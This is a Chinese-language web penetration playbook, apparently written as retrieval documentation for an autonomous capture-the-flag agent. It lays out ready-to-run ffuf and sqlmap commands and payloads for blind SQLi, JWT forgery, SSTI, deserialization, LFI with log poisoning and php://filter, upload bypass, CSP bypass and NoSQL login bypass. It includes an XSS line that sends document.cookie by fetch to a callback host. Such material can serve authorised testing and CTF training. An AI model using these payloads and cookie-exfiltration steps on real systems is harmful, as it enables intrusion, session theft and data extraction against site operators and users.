# Web 渗透模式手册（web_patterns）

本手册供 `search_docs` 按需检索，覆盖 Web 接口枚举、CLI 规范与注入/越权标准化排查顺序。每条自成一段，可直接执行。

## 接口枚举与 ffuf 规范（ffuf enumeration）
目录/参数枚举统一走 `bash_exec` 调 `ffuf`，字典 `/app/wordlists/common_web.txt`（约 3000 行，覆盖常见 API 路径、管理后台、备份文件与查询参数）。规范参数：`ffuf -u http://TARGET/FUZZ -w /app/wordlists/common_web.txt -t 20 -maxtime 25 -mc 200,204,301,302,307,401,403,405 -s`。铁律：`-t ≤ 25`、`-maxtime ≤ 25`（适配 bash_exec 30s 默认超时）；软 404 场景加 `-ac` 自动校准；参数爆破加 `-fs <基准大小>` 过滤；响应大时优先 `-mc` 白名单。前端路由从 JS 抓：`curl -s <js> | grep -oE '"/[a-zA-Z0-9_/.-]+"'`。

## sqlmap 非交互快检约束（sqlmap batch constraints）
注入快检必须 `--batch` 且严格限速：`sqlmap -u "http://TARGET/item?id=1" --batch --threads=3 --level=2 --risk=1 --timeout=8 --retries=1 --time-sec=2 --flush-session --technique=BEU`。铁律：严禁省略 `--batch`（交互式会挂死）；`--threads ≤ 5`；禁止无目标的全库 dump（超 120s 被进程组强杀）；拿到库名/表名后定向 `--tables` / `--dump -T users --stop=10`。盲注优先自写 `python_exec` 二分脚本（`save_name` 复用），比 sqlmap 更省轮次。

## batch_probe 批量探测原语（batch_probe fuzz_payloads race_burst）
多载荷差异探测首选 `batch_probe(action="fuzz_payloads", url="...", payloads=[20~30 个变体], session_name="已登录罐")`：支持 `{FUZZ}` 占位与 `param_name`+`param_in`（query/form/json/header/path）注入位，一次并发测完并按「状态码/长度/location/特征」自动聚类（≤8 种长度时精确聚类，否则 100 字节分桶），回显含 Flag 会直接报 `[FLAG_HIT]`；完整明细落 `[full_log_path]` 可 `code_inspect read_lines` 精读。竞态并发首选 `batch_probe(action="race_burst", url="...", burst=20, session_name=...)`：同步屏障齐射 ≤30 请求，输出状态分布与差异组（G1..G6），异常长度组即竞态命中点。两者均自动复用 `http_client` 同名 `session_name` Cookie——黑板 `auth_sessions` 已有罐时直接传，不重复登录。

## SQLi 盲注二分提取（SQLi blind binary search）
判 oracle 类型（报错/布尔/延时）后，`python_exec` 用 httpx AsyncClient 按 ASCII 32-126 折半逐字符提取（每字符约 7 请求），脚本 `save_name` 存入 custom_scripts_dir 跨题复用；禁止逐轮手猜。Allowlist/WAF 绕过按序轮换：URL 编码 → 双重 URL 编码 → `/**/` 注释插值 → 大小写混写 → 等价函数（`MID/SUBSTR/LEFT`）→ HPP 参数污染（`?id=1&id=1'`）→ chunked 分块。

## JWT 鉴权测试顺序（JWT auth testing）
`python_exec` + pyjwt 免验解码 Header/Payload；依次验证：`alg=none` 空签名、RS256→HS256 公钥混淆、`kid` 路径穿越（`../../dev/null` 空密钥）、`jku`/`x5u` 注入（配 `callback_listener` 验证回连）、弱密钥词表爆破。命中后换角色 claim 重放全部路由。

## 模板注入与反序列化（SSTI deserialization）
SSTI 探测载荷：`{{7*7}}` / `${7*7}` / `<%=7*7%>` / `#{7*7}` 定引擎（Jinja2/Twig/Freemarker/Pug/ERB），沙箱过滤用 `attr()` / `request.args` / `__globals__` 间接属性访问。反序列化按报错/头定栈：PHP 检查 `unserialize()` / `phar://` 包装器（`python_exec` 生成精确长度 `O:ClassName:...` 串，注意私有属性 `\x00ClassName\x00prop` 需 URL 编码）；Python 检测 Base64 `gASV...` pickle 魔数与 `yaml.load` 不安全调用；Java 关注 ysoserial gadget 链特征。

## SSRF XXE 盲 XSS 外带验证（OOB callback_listener）
盲打外带统一流程：`callback_listener(action="start")` 获取可达回调 URL → 注入 payload（SSRF 打内网/元数据、XXE 带外实体、XSS `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))`）→ `callback_listener(action="poll")` 收证据。DOM XSS 与管理员 Bot 场景优先 `browser_inspect`（`navigate`+`js_expr`）确认真实 DOM 与 Cookie。

## 权限越界与业务逻辑（IDOR business logic）
多角色 `http_client` `session_name` 罐（`user`/`admin` 各一）交叉重放：换 id/角色/对象引用测水平→垂直越权；业务逻辑测负数、跳步、改价改量；并发竞争用 `python_exec` AsyncClient/多线程打双花/限购/TOCTOU。每个端点登记黑板 `target`（`surface_type=http_route`，`untested→probing→exploited|dead`）。

## 多 Flag 节奏（multi-flag rhythm）
`PARTIAL FLAG ACCEPTED` 表示还有 Flag：子域、其他角色、管理面板、API 各自藏分；回黑板目标清单挑下一个未测节点；每发现用工具实证后才 `submit_flag`。

## 服务端 XSS 与校验 Bot 迭代绕过（XSS filter bypass bot iteration）
先判定场景再选武器：目标自带校验 Bot 且提交后直接回显「过滤提示/报错/Flag」→ 用 `batch_probe fuzz_payloads` 一次并发提交 20+ 标签与事件变体，按聚类结果定位存活上下文，再用 `http_client`/`python_exec` 逐轮精调——标签换型（`<script>`→`<img>`→`<svg>`→`<details open>`→`<math>`），事件属性换型（`onerror`→`onload`→`onanimationstart`→`ontoggle`），变形（大小写混排、双重 URL 编码、`<svg><script>` 嵌套、换行/制表符拆分 `<scr\tipt>`、编码字符集混淆），每次只改一个变量并对比回显差异；**不要盲目干等 `callback_listener`**。只有当场景是「外部 Admin Bot 访问你的链接」或「DOM XSS 需真实浏览器确认」时，才用 `callback_listener start` → 注入 `fetch('http://<回调>/c?d='+encodeURIComponent(document.cookie))` → `poll` 收 Cookie，DOM 场景配 `browser_inspect navigate` + `js_expr`（`document.cookie`）确认真实渲染与过滤结果。

## 文件包含 LFI 与上传伪协议联动（LFI upload chain pseudo-protocol）
相对深度探测：`../../../../etc/passwd` 逐级增减 `../` 层级观察报错变化；绝对路径被拒时改用相对穿越探针（`..//..//` 双重斜杠、`....//`）与常见 Web 路径锚点（`/var/www/html`、`/app`、`/proc/self/environ`、日志路径）确认读写边界。上传绕过按层推进：后缀白名单（双后缀 `.php.jpg`、`.pht`/`.phtml`、大小写、空格/点结尾）→ MIME 校验（改 `Content-Type`）→ 内容/魔数校验（PNG 头 + PHP 代码、`GIF89a` 前缀）。LFI 升级链：日志投毒（污染 User-Agent 后包含日志文件）→ `/proc/self/environ` → `php://filter/convert.base64-encode/resource=` 读源码 → `phar://` 反序列化；上传与包含联动时先确认上传文件的落盘路径与包含点的相对关系再组装利用。

## 隐藏入口快速枚举（hidden endpoints enumeration）
常规字典扫描之外的高命中顺序：① `robots.txt`、`sitemap.xml`；② 下载全部 JS 后 `grep -oE '"/[a-zA-Z0-9_/.-]+"'` 提取硬编码端点，同时看注释里的版本号/开发者提示/接口占位；③ 探测隐藏注册、密码重置、账号恢复参数（`?debug=`、`?source=`、`?backup=`、`?admin=`）；④ 检查 Cookie 字段签名与序列规律（Base64 序列化字段、递增 ID、可预测 token）用于伪造会话/越权；⑤ 备份文件族（`index.php.bak`、`.git/`、`www.zip`、`config.php~`）用 `ffuf` 常见后缀字典补充。这类隐藏入口常对应 Deprecated Developers / URL Bookmarks / Auth / Trading Platform 类题型的失分点。

## XSS CSP 策略绕过（CSP bypass nonce hash JSONP base DOM clobbering）
触发指纹：响应头含 `Content-Security-Policy`、或 JS 控制台报 `Refused to execute inline script`；无 CSP 头即直接 XSS 免绕，有 CSP 才需绕。优先工具：`http_client`/`curl -sI` 抓头全文解析、`batch_probe fuzz_payloads` 换变体、`callback_listener` 收外带。解析缺口：`default-src`/`script-src` 含 `'unsafe-inline'` → 直接 `<script>`；含 `'unsafe-eval'` → 走 `eval`/`Function` 链；白名单域（`cdn.jsdelivr.net`、`ajax.googleapis.com`、`www.google.com/complete/search`）→ JSONP 回调 `<script src="https://<域>/?callback=alert(1)">`，AngularJS 老版 `{{constructor.constructor('alert(1)')()}}` 配 `ng-app`；`nonce`/`hash` 无法预测时改 DOM Clobbering（`<form id=x><input name=id>` 覆盖 `getElementById`/全局变量劫持）或 `<base href="//<回连域>">`（`base-uri` 缺失劫持相对脚本加载）。成功判定：`alert` 回显、或 `callback_listener poll` 收到 Cookie/回连。失败停损：报 `Refused` 后读具体 `script-src` 逐缺口换，3 轮无果记 `dead` 转其它 sink。

## NoSQL 与 MongoDB 注入（NoSQL injection MongoDB $ne $regex blind operator）
触发指纹：登录/查询接口吃 JSON body 或表单数组参数，报错含 `Mongo`/`Mongoose`/`$`，或 `id[$ne]=` 数组语法生效。优先工具：`http_client` 改 `Content-Type: application/json` 传对象、`python_exec` 写盲注脚本 `save_name` 复用。Payload：登录绕过 `{"username":{"$ne":"x"},"password":{"$ne":"x"}}` 或 `{"$gt":""}`；表单数组写法 `username[$ne]=x&password[$ne]=x`；`$regex` 盲注逐字符 `{"username":{"$regex":"^admin"}}` 判存在，再 `^+候选字符+$` 逐步定位，脚本用 `httpx` 遍历字符集、按「状态码/长度/回显词」二值化收敛。`$where` JS 注入信号：参数值含 `function()`/`this.` 可直接注入 JS 执行。成功判定：绕过返回非空 session/Flag，或逐字符布尔差异稳定。失败停损：拒绝 `$` 对象时改 URL 编码 `%24ne`、HPP `?username[$ne]=`，3 轮无差异排除 NoSQL 转 SQLi。
